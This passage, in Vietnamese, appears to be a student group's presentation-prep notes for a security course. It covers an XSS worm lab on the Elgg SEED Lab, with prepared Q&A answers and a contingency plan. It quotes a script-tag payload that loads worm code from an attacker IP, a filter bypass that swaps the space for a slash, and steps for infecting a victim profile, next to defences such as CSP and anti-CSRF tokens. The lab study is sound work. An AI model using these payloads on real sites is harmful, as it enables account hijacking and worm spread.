  - **Trả lời:** *"Dạ thưa thầy, thẻ `<img src=x onerror=...>` vẫn có thể dùng được, nhưng để gọi tải file js bên ngoài thì trong `onerror` ta lại phải viết thêm hàm `import()` hoặc tạo động element script qua DOM, khiến tổng độ dài chuỗi dễ vượt quá 250 ký tự. Sử dụng trực tiếp `<script src=...>` vừa ngắn gọn nhất (chỉ 47 ký tự), vừa có tính tương thích cao nhất trên mọi trình duyệt mà không cần thêm mã bổ trợ ạ."*
- **Câu hỏi 2:** *"Nếu ứng dụng web chặn dấu cách (space) trong Brief Description thì payload của em có chạy được không và khắc phục thế nào?"*
  - **Trả lời:** *"Dạ thưa thầy, trong payload `<script src=...>` của em chỉ có đúng 1 dấu cách giữa `script` và `src`. Nếu bị lọc dấu cách, em có thể thay thế dấu cách đó bằng ký tự xuyệt `/` (`<script/src=...>`) hoặc ký tự xuống dòng, trình duyệt HTML parser vẫn phân tách thuộc tính hoàn toàn chính xác mà độ dài không hề tăng thêm ạ."*

### 2. Dành cho bạn Hà Minh Quang (Chuyên môn: Cơ chế Worm & Phòng thủ)
- **Câu hỏi 1:** *"Thầy chưa hiểu rõ: Vì sao em khẳng định HttpOnly cookie không bảo vệ được trước con sâu này? Hãy giải thích rõ bản chất."*
  - **Trả lời:** *"Dạ thưa thầy, cờ `HttpOnly` sinh ra là để ngăn chặn mã JavaScript độc hại đọc giá trị cookie thông qua thuộc tính `document.cookie`. Tuy nhiên, con XSS Worm này không cần đọc hay gửi cookie của nạn nhân về cho hacker. Bản thân con worm chạy trực tiếp trong trang web của nạn nhân (cùng Origin), và nó dùng API như `fetch()` hoặc `XMLHttpRequest` để gửi request POST sửa đổi thông tin. Theo cơ chế mặc định của trình duyệt, mọi request cùng nguồn gốc (same-origin) đều được trình duyệt TỰ ĐỘNG đính kèm cookie phiên của người dùng. Do đó máy chủ vẫn coi request đó là hợp lệ và cho phép sửa đổi hồ sơ. Muốn chặn thì bắt buộc phải dùng Anti-CSRF token kết hợp kiểm tra nguồn gốc request hoặc chặn từ gốc bằng CSP và Output Encoding ạ."*
- **Câu hỏi 2:** *"Nếu ứng dụng web có cấu hình CSP là `script-src 'self'`, con sâu của nhóm em có chạy được không?"*
  - **Trả lời:** *"Dạ thưa thầy, nếu có `script-src 'self'`, con sâu của nhóm em sẽ BỊ CHẶN NGAY LẬP TỨC ở bước tải tài nguyên. Vì thẻ `<script src=http://10.0.2.5:8000/w.js>` cố gắng tải file từ một origin khác (`10.0.2.5:8000` khác với origin của ứng dụng web). Trình duyệt sẽ từ chối kết nối và quẳng lỗi vi phạm CSP, khiến chu trình lây lan bị bẻ gãy hoàn toàn ạ."*

### 3. Dành cho bạn Nguyễn Đức Quang (Chuyên môn: Kiến trúc, Kiểm thử & Đạo đức)
- **Câu hỏi 1:** *"Nhóm em báo cáo có 9 ca kiểm thử bị BLOCKED. Vậy nếu thầy cung cấp một môi trường máy ảo Elgg SEED Lab hoàn chỉnh ngay bây giờ, nhóm cần làm gì để chuyển 9 ca này sang PASS?"*
  - **Trả lời:** *"Dạ thưa thầy, để chuyển 9 ca BLOCKED sang PASS trên lab thật, nhóm em chỉ cần thực hiện 3 bước đơn giản: Thứ nhất, cập nhật địa chỉ IP thật của máy chủ tấn công vào file `payload/brief_description.txt` và sửa lại endpoint POST trong file `webroot/w.js` cho khớp với form sửa profile của Elgg. Thứ hai, khởi động `exploit.py` trên máy attacker. Thứ ba, dùng tài khoản Samy paste payload vào trường Brief Description, sau đó dùng tài khoản Alice đăng nhập để truy cập xem hồ sơ của Samy. Khi đó nhóm sẽ thu thập log thực tế xác nhận Alice tự kết bạn và bị đổi About me để hoàn tất nghiệm thu các ca T2 đến T9 ạ."*
- **Câu hỏi 2:** *"Trong file `exploit.py`, tại sao nhóm không dùng lệnh ngắn gọn `python -m http.server 8000` mà lại viết một script riêng?"*
  - **Trả lời:** *"Dạ thưa thầy, lệnh `python -m http.server` mặc định cho phép duyệt thư mục và có thể tiềm ẩn nguy cơ lộ các file khác trong máy nếu không cẩn thận. Nhóm em chủ động viết file `exploit.py` kế thừa từ `SimpleHTTPRequestHandler` để: (1) Chỉ phục vụ đúng thư mục `webroot`, (2) Thiết lập chặt chẽ Content-Type chuẩn cho JavaScript, và (3) Triển khai cơ chế kiểm tra an toàn chặn đứng tấn công Path Traversal nếu có kẻ xấu cố tình gửi request `../` để đọc file hệ thống của nhóm ạ."*

---

## V. Kế hoạch Dự phòng & Xử lý Tình huống Sự cố (Contingency Plan)

1. **Nếu thời gian báo cáo bị ban giám khảo rút ngắn (chỉ còn 5–7 phút):**
   - **Đức Quang:** Lược bớt phần mở đầu, đi thẳng vào tuyên bố mục tiêu và nguyên tắc an toàn (Slide 1: 30s; gộp Slide 6 & 7 báo cáo nhanh kết quả 12/12 PASS trong 45s).
   - **Văn Tài:** Trình bày nhanh Slide 2 (30s) và tập trung nhấn mạnh Slide 4 (giải pháp 47/250 ký tự) cùng Slide 5 trong 60s.
   - **Minh Quang:** Lướt qua Slide 3 và Slide 8 (45s), tập trung làm rõ Slide 9 (Phòng thủ đa tầng & bẫy HttpOnly) và chốt Slide 10 trong 45s.
2. **Nếu một thành viên bị nghẹn lời hoặc quên kịch bản:**
   - Bạn đứng bên cạnh lập tức tiếp lời bằng cách mở đầu tự nhiên: *"Bổ sung thêm ý của bạn Tài/Quang..."* để duy trì dòng chảy liên tục của bài báo cáo.
3. **Nếu máy chiếu gặp sự cố không lên hình:**
   - Nhóm trưởng Quang chủ động trình bày miệng theo cấu trúc 3 phần đã chuẩn bị, bạn Tài mở sẵn tài liệu in hoặc bản PDF trên laptop cá nhân để ban giám khảo theo dõi.

---
*Tài liệu được biên soạn và chuẩn hóa bởi Nhóm 3 — Môn An toàn máy tính.*  
*Cập nhật lần cuối: Tháng 11/2026.*